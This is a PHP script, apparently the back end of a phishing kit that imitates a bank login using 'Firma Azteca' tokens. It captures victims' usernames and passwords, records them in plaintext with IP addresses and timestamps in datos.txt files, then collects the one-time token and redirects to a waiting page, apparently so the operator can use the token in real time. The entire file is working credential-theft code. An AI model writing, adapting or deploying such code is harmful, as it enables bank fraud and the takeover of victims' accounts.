<?php
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    
    // CASO 1: Si viene el usuario y la clave desde el primer formulario de login
    if (isset($_POST['usuario']) && isset($_POST['clave'])) {
        $usuario = trim($_POST['usuario']);
        $clave = trim($_POST['clave']);

        // Guardar en sesión para usarlo después cuando llegue el token
        $_SESSION['usuario'] = $usuario;
        $_SESSION['clave'] = $clave;

        // Capturar la IP real considerando el proxy de Render
        $ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
        if (strpos($ip_cliente, ',') !== false) {
            $ip_parts = explode(',', $ip_cliente);
            $ip_cliente = trim($ip_parts[0]);
        }
        $_SESSION['ip'] = $ip_cliente;

        // Registrar el ingreso de Usuario y Clave en los archivos de texto
        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: Pendiente | Estado: Pendiente Token\n";

        @file_put_contents("/tmp/datos.txt", $registro, FILE_APPEND);
        @file_put_contents("datos.txt", $registro, FILE_APPEND);

        // Redirigir a la página de la firma / token (acces.php)
        header("Location: acces.php");
        exit();
    }

    // CASO 2: Si viene el token del formulario de acces.php
    if (isset($_POST['token_completo'])) {
        $token = trim($_POST['token_completo']);
        
        $usuario = isset($_SESSION['usuario']) ? $_SESSION['usuario'] : 'No disponible';
        $clave = isset($_SESSION['clave']) ? $_SESSION['clave'] : 'No disponible';

        $ip_cliente = $_SESSION['ip'] ?? ($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR']);
        if (strpos($ip_cliente, ',') !== false) {
            $ip_parts = explode(',', $ip_cliente);
            $ip_cliente = trim($ip_parts[0]);
        }

        // Guardar estado del token
        $_SESSION['token'] = $token;
        $_SESSION['estado_token'] = 'pendiente';

        // Registro actualizado con el Token recibido
        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: " . $token . " | Estado: Token Recibido\n";

        @file_put_contents("/tmp/datos.txt", $registro, FILE_APPEND);
        @file_put_contents("datos.txt", $registro, FILE_APPEND);

        // Redirigir a la página de espera activa (polling)
        header("Location: espera.php");
        exit();
    }
}
?>
